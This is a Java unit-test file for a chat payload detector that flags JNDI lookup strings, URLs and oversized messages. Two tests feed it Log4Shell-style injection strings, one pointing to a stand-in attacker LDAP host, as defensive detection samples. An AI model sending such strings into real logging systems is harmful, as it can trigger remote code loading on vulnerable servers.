package net.onelitefeather.lanius;

import org.junit.jupiter.api.Test;

import java.util.Set;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.junit.jupiter.api.Assertions.assertFalse;

class PayloadDetectorTest {

    @Test
    void lookupStringIsDetectedInAnyLetterCase() {
        assertEquals(Set.of(PayloadKind.JNDI), PayloadDetector.detect("${JNDI:ldap://evil.example/a}"));
    }

    @Test
    void lookupStringIsDetectedInLowerCase() {
        assertTrue(PayloadDetector.detect("${jndi:ldap://x}").contains(PayloadKind.JNDI));
    }

    @Test
    void urlIsDetectedForHttpAndHttps() {
        assertEquals(Set.of(PayloadKind.URL), PayloadDetector.detect("get http://a.example"));
        assertEquals(Set.of(PayloadKind.URL), PayloadDetector.detect("get https://a.example"));
    }

    @Test
    void textOf256CharactersIsNotOversized() {
        assertFalse(PayloadDetector.detect("a".repeat(256)).contains(PayloadKind.OVERSIZED));
    }

    @Test
    void textOf257CharactersIsOversized() {
        assertEquals(Set.of(PayloadKind.OVERSIZED), PayloadDetector.detect("a".repeat(257)));
    }

    @Test
    void repeatedLookupStringIsCountedOnce() {
        Set<PayloadKind> kinds = PayloadDetector.detect("${a} ${b} ${c}");
        assertEquals(Set.of(PayloadKind.JNDI), kinds);
    }

    @Test
    void oversizedChatWithUrlYieldsBothKinds() {
        String text = "https://a.example " + "x".repeat(300);
        assertEquals(Set.of(PayloadKind.URL, PayloadKind.OVERSIZED), PayloadDetector.detect(text));
    }

    @Test
    void ordinaryTextYieldsNoKind() {
        assertTrue(PayloadDetector.detect("hello there").isEmpty());
    }

    @Test
    void contractNamesMatchTheTelemetryContract() {
        assertEquals("jndi", PayloadKind.JNDI.contractName());
        assertEquals("url", PayloadKind.URL.contractName());
        assertEquals("oversized", PayloadKind.OVERSIZED.contractName());
    }
}
